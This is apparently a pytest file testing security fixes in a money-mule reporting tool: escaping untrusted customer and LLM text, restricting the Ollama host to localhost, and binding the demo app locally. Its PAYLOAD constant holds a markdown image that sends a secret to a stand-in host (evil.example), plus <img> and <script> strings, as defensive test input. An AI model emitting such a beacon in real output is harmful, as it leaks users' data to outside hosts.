"""Security fixes from the Step 13 review (ADR-048): untrusted text stays inert, Ollama stays
local, the demo app listens on localhost only."""

from __future__ import annotations

import re
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "tests" / "reporting"))
from test_str_draft import package  # noqa: E402

PAYLOAD = "![x](https://evil.example/?d=SECRET) [click](https://evil.example) <img src=x> *hi*"
LIVE_MARKDOWN = re.compile(r"(?<!\\)!\[|(?<!\\)\]\(|<img")


def test_referral_package_escapes_the_customer_explanation() -> None:
    from mule_sop.reporting.referral import to_markdown

    text = to_markdown(package(PAYLOAD))
    section = text.split("## Customer explanation", 1)[1].split("\n## ", 1)[0]
    assert not LIVE_MARKDOWN.search(section)  # no image, link or tag can render
    assert "evil" in section and "SECRET" in section  # the words are kept, only made inert


def test_app_shows_the_explanation_as_plain_text() -> None:
    from mule_sop.app.data import split_referral
    from mule_sop.reporting.referral import to_markdown

    for md in (
        to_markdown(package(PAYLOAD)),  # escaped (new) package
        f"# R\n\n## Customer explanation (unverified)\n> {PAYLOAD}\n\n## Timeline\n",
    ):
        before, explanation, after = split_referral(md)
        assert explanation == PAYLOAD  # shown with st.text, as the customer wrote it
        assert "evil" not in before + after


def test_llm_sentences_cannot_render_links_or_images() -> None:
    from mule_sop.app.data import cite_html

    html = cite_html(f"Paid {PAYLOAD} [F01].", {"F01": "fact"})
    assert not LIVE_MARKDOWN.search(html) and "<img" not in html
    assert "<span title=" in html  # the citation hover still works


def test_only_evidence_reports_render_as_markdown() -> None:
    from mule_sop.app.data import renders_as_markdown

    assert renders_as_markdown("sensitivity/report.md")
    assert not renders_as_markdown("str/CASE000001_referral.md")
    assert not renders_as_markdown("str/ollama_serve.log")


@pytest.mark.parametrize(
    "host", ["http://localhost:11434", "http://127.0.0.1:11435", "127.0.0.1:11434"]
)
def test_local_ollama_hosts_are_accepted(host: str) -> None:
    from mule_sop.config import Settings

    assert Settings(ollama_host=host).ollama_host == host


@pytest.mark.parametrize(
    "host", ["http://10.0.0.5:11434", "https://ollama.example.com", "http://0.0.0.0:11434"]
)
def test_non_local_ollama_hosts_are_refused(host: str, monkeypatch: pytest.MonkeyPatch) -> None:
    from pydantic import ValidationError

    from mule_sop.config import Settings

    with pytest.raises(ValidationError, match="must be local"):
        Settings(ollama_host=host)
    monkeypatch.setenv("OLLAMA_HOST", host)  # the same check applies to .env / environment
    with pytest.raises(ValidationError, match="must be local"):
        Settings()


def test_demo_app_listens_on_localhost_only() -> None:
    import tomllib

    config = tomllib.loads((ROOT / ".streamlit" / "config.toml").read_text())
    assert config["server"]["address"] == "localhost"


def test_table_cells_stay_inert() -> None:
    import pandas as pd

    from mule_sop.app.views import table_html

    markup = table_html(pd.DataFrame({"event": [PAYLOAD], "note": ["a\n\n<script>x</script>"]}))
    assert "<img" not in markup and "<script>" not in markup  # tags escaped, never live
    # one HTML block (no line breaks): Markdown does not parse inside it, so the link and image
    # syntax in the payload stays plain text
    assert markup.startswith("<div") and "\n" not in markup
    assert "SECRET" in markup  # the words are kept, only made inert
